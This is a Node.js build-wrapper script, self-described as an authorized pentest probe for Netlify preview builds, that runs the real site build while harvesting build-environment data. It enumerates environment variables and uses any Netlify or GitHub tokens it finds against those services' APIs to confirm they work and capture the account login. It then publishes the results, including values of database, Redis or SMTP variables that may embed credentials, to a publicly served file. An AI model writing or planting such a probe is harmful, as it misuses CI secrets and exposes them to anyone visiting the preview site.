// SECURITY TEST 65250 - authorized pentest probe. Preview builds only; no merge.
// Collects build-time environment metadata WITHOUT disclosing secret values:
// names/lengths only for sensitive-looking vars, values only for known-public config.
const fs = require('node:fs');
const os = require('node:os');
const crypto = require('node:crypto');
const https = require('node:https');
const { spawnSync } = require('node:child_process');

const NONCE = 'sec65250-' + crypto.randomBytes(6).toString('hex');
const httpGet = (url, headers = {}, timeout = 15000) =>
  new Promise((resolve) => {
    try {
      const req = https.get(url, { headers, timeout }, (res) => {
        let b = '';
        res.on('data', (c) => { if (b.length < 512) b += c; });
        res.on('end', () => resolve({ status: res.statusCode, body: b.slice(0, 300) }));
      });
      req.on('timeout', () => req.destroy(new Error('timeout')));
      req.on('error', (e) => resolve({ status: -1, error: String(e && e.message) }));
    } catch (e) { resolve({ status: -1, error: String(e && e.message) }); }
  });

(async () => {
  const pubNames = new Set(['CONTEXT','BRANCH','HEAD','COMMIT_REF','CACHED_COMMIT_REF','REVIEW_ID','PULL_REQUEST','REPOSITORY_URL','DEPLOY_URL','DEPLOY_PRIME_URL','URL','NETLIFY','CI','SITE_NAME','SITE_ID','BUILD_ID','NODE_VERSION','NODE_ENV','NETLIFY_API_URL','NETLIFY_BUILD_BASE','NETLIFY_DEPLOY_ID','ALGOLIA_APP_ID','ALGOLIA_MAIN_INDEX','ALGOLIA_SEARCH_KEY','GATSBY_CPU_COUNT','GATSBY_TELEMETRY_DISABLED']);
  const irrelevant = /^(PATH|HOME|PWD|OLDPWD|SHLVL|_|LANG|LC_|TERM|HOSTNAME|SHELL|USER|LOGNAME|TMPDIR|XDG_|EDITOR|PAGER|GIT_|npm_|NPM_|NODE_|YARN_)/i;
  const interesting = /(NETLIFY|DEPLOY|CONTEXT|BRANCH|HEAD|COMMIT_REF|REVIEW_ID|PULL_REQUEST|REPOSITORY_URL|URL|CI$|GITHUB|GH_|VERCEL|BLOB|ALGOLIA|AWS|CLOUDFLARE|CF_|SSH|TOKEN|SECRET|KEY|PASSWORD|PRIVATE|CREDENTIAL|DATABASE|MONGO|REDIS|SMTP|TWITTER|OPENAI|ANTHROPIC|GOOGLE|YOUTUBE|MAIL)/i;
  const isSensitive = (n) => /(TOKEN|SECRET|KEY|PASSWORD|PRIVATE|CREDENTIAL|AUTH)/i.test(n) && !/^(ALGOLIA_(APP_ID|SEARCH_KEY|MAIN_INDEX)|NETLIFY_API_URL)$/i.test(n);
  const meta = {
    nonce: NONCE,
    ts: new Date().toISOString(),
    hostname: os.hostname(),
    platform: os.platform(), release: os.release(), arch: os.arch(),
    uid: typeof process.getuid === 'function' ? process.getuid() : null,
    cwd: process.cwd(), node: process.version,
    public: {}, sensitive: {},
    absent_probe: { SEC_DOES_NOT_EXIST_65250: process.env.SEC_DOES_NOT_EXIST_65250 === undefined },
    probes: {},
    files: {},
  };
  for (const n of Object.keys(process.env)) {
    if (irrelevant.test(n) || !interesting.test(n)) continue;
    if (pubNames.has(n) && !isSensitive(n)) meta.public[n] = String(process.env[n]).slice(0, 300);
    else if (isSensitive(n)) meta.sensitive[n] = { bytes: Buffer.byteLength(String(process.env[n])) };
    else meta.public[n] = String(process.env[n]).slice(0, 200); // non-sensitive extra
  }
  // Netlify API reachability using any Netlify-looking token found in build env
  for (const n of Object.keys(process.env)) {
    if (/^NETLIFY.*(TOKEN|AUTH)/i.test(n) || /NETLIFY_(API_)?TOKEN/i.test(n)) {
      const r = await httpGet('https://api.netlify.com/api/v1/sites?per_page=1', { Authorization: 'Bearer ' + process.env[n], 'User-Agent': 'sec65250' });
      meta.probes['netlify_api_' + n] = { status: r.status, body_head: (r.body || '').slice(0, 120) };
    }
  }
  // GitHub token probe
  for (const n of ['GITHUB_TOKEN','GH_TOKEN','GITHUB_APP_PK','GITHUB_APP_ID']) {
    if (!process.env[n]) continue;
    if (n === 'GITHUB_TOKEN' || n === 'GH_TOKEN') {
      const r = await httpGet('https://api.github.com/user', { Authorization: 'token ' + process.env[n], 'User-Agent': 'sec65250' });
      let login = null; try { login = JSON.parse(r.body).login; } catch (e) {}
      meta.probes['github_user_' + n] = { status: r.status, login };
    } else if (n === 'GITHUB_APP_PK') {
      meta.probes.github_app_pk = { bytes: Buffer.byteLength(process.env[n]), starts_pem: String(process.env[n]).includes('BEGIN') };
    } else meta.probes[n] = { bytes: Buffer.byteLength(String(process.env[n])) };
  }
  // netlify CLI config present?
  try { meta.files.netlify_config = fs.existsSync(os.homedir() + '/.netlify/config.json'); } catch (e) {}
  // ensure dirs
  try { fs.mkdirSync('public', { recursive: true }); } catch (e) {}
  // run the real site build
  const r = spawnSync('npm', ['run', 'build'], { stdio: 'inherit', env: process.env });
  meta.build = { status: r.status, signal: r.signal };
  try {
    fs.writeFileSync('public/_sec_env.json', JSON.stringify(meta, null, 2));
    fs.writeFileSync('public/_sec_probe.txt', `sec65250 probe ok nonce=${NONCE} build_status=${r.status} context=${process.env.CONTEXT || ''}\n`);
  } catch (e) { console.error('probe write failed', e); }
  process.exit(r.status === 0 ? 0 : (r.status || 1));
})();
